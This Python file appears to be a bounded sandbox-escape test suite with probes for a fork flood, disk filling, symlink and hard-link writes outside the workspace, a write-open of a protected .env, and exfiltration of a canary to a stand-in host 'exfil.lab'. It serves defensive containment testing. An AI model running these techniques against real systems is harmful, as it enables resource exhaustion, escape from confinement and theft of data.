"""Bounded Day24 probes. Use exclusively the synthetic lab fixtures."""
import errno
import os
import subprocess
import sys
import tempfile
import urllib.error
import urllib.request
from pathlib import Path

OUTSIDE = Path(os.environ.get('D24_OUTSIDE', str(Path.home() / 'd24_outside.txt')))
WORKSPACE = Path(os.environ.get('D24_WORKSPACE', 'workspace')).resolve()
EXFIL_URL = os.environ.get('D24_EXFIL_URL', 'http://exfil.lab:8099/collect')
DENIED = {errno.EPERM, errno.EACCES, errno.EROFS}


def detail(name, message):
    print(f'{name}: {message}', file=sys.stderr)


def failure(name, exc, allowed):
    detail(name, repr(exc))
    return 'blocked' if exc.errno in allowed else f'error: {exc}'


def fork_probe(n=40):
    procs = []
    try:
        for _ in range(n):
            procs.append(subprocess.Popen(['sleep', '3']))
        detail('fork_bomb', f'created {len(procs)} processes')
        return 'LEAKED'
    except OSError as exc:
        return failure('fork_bomb', exc, {errno.EAGAIN})
    finally:
        for p in procs:
            if p.poll() is None:
                p.kill()
            p.wait()


def disk_probe(mb=80, path=None):
    dirs = [Path(path or os.environ['D24_FILL_PATH'])] if path or 'D24_FILL_PATH' in os.environ else [Path('/tmp'), WORKSPACE]
    for d in dirs:
        try:
            f = tempfile.NamedTemporaryFile(prefix='d24-fill-', dir=d)
        except OSError as exc:
            detail('disk_fill_setup', repr(exc))
            continue
        with f:
            try:
                for _ in range(mb):
                    f.write(b'x' * (1 << 20))
                    f.flush()
                detail('disk_fill', f'wrote {mb} MiB to {d}')
                return 'LEAKED'
            except OSError as exc:
                return failure('disk_fill', exc, {errno.ENOSPC, errno.EDQUOT, errno.EFBIG})
    return 'error: no writable test directory'


def _write_through(name, make_link):
    if OUTSIDE.name != 'd24_outside.txt' or not OUTSIDE.is_file() or OUTSIDE.is_symlink():
        return 'error: missing or invalid dedicated outside fixture'
    # Unique path; never unlink or overwrite a pre-existing file.
    link = WORKSPACE / ('d24-' + name + '-' + os.urandom(6).hex())
    made = False
    try:
        make_link(OUTSIDE.resolve(), link)
        made = True
        # Test write-open only: no need to change the fixture to establish write access.
        fd = os.open(link, os.O_WRONLY | os.O_APPEND)
        os.close(fd)
        detail(name, 'write-open succeeded through link')
        return 'LEAKED'
    except OSError as exc:
        return failure(name, exc, DENIED)
    finally:
        if made:
            link.unlink(missing_ok=True)


def symlink_probe():
    return _write_through('symlink_traversal', os.symlink)


def hardlink_probe():
    return _write_through('hard_link', os.link)


def exfil_probe(canary):
    import re
    from urllib.parse import urlparse
    u = urlparse(EXFIL_URL)
    if not re.fullmatch(r'LOGIX_CANARY_[0-9a-f]{16}', canary) or u.scheme != 'http' or u.hostname not in {'exfil.lab', '127.0.0.1'} or u.port != 8099 or u.path != '/collect':
        return 'error: only the synthetic local lab listener is allowed'
    try:
        with urllib.request.urlopen(EXFIL_URL, data=canary.encode(), timeout=3) as response:
            detail('exfiltration', f'HTTP {response.status}')
        return 'LEAKED'
    except urllib.error.HTTPError as exc:
        detail('exfiltration', repr(exc))
        return 'blocked' if exc.code == 403 else f'error: HTTP {exc.code}'
    except urllib.error.URLError as exc:
        # A refused connection, DNS error or timeout alone is not evidence of enforcement.
        reason = exc.reason
        detail('exfiltration', repr(reason))
        if isinstance(reason, OSError) and reason.errno in {errno.ENETUNREACH, errno.EHOSTUNREACH, errno.EACCES, errno.EPERM}:
            return 'blocked'
        return f'error: {reason}'
    except OSError as exc:
        return failure('exfiltration', exc, {errno.ENETUNREACH, errno.EHOSTUNREACH, errno.EACCES, errno.EPERM})


def protected_env_probe():
    """Probe 6: attempt write-open of the synthetic protected .env, without modifying bytes."""
    fixture = WORKSPACE / '.env'
    if not fixture.is_file() or fixture.is_symlink():
        return 'error: missing or invalid fixture'
    try:
        fd = os.open(fixture, os.O_WRONLY | os.O_APPEND | os.O_NOFOLLOW)
        os.close(fd)
        detail('protected_env_write', 'write-open succeeded; no bytes modified')
        return 'LEAKED'
    except OSError as exc:
        return failure('protected_env_write', exc, DENIED)
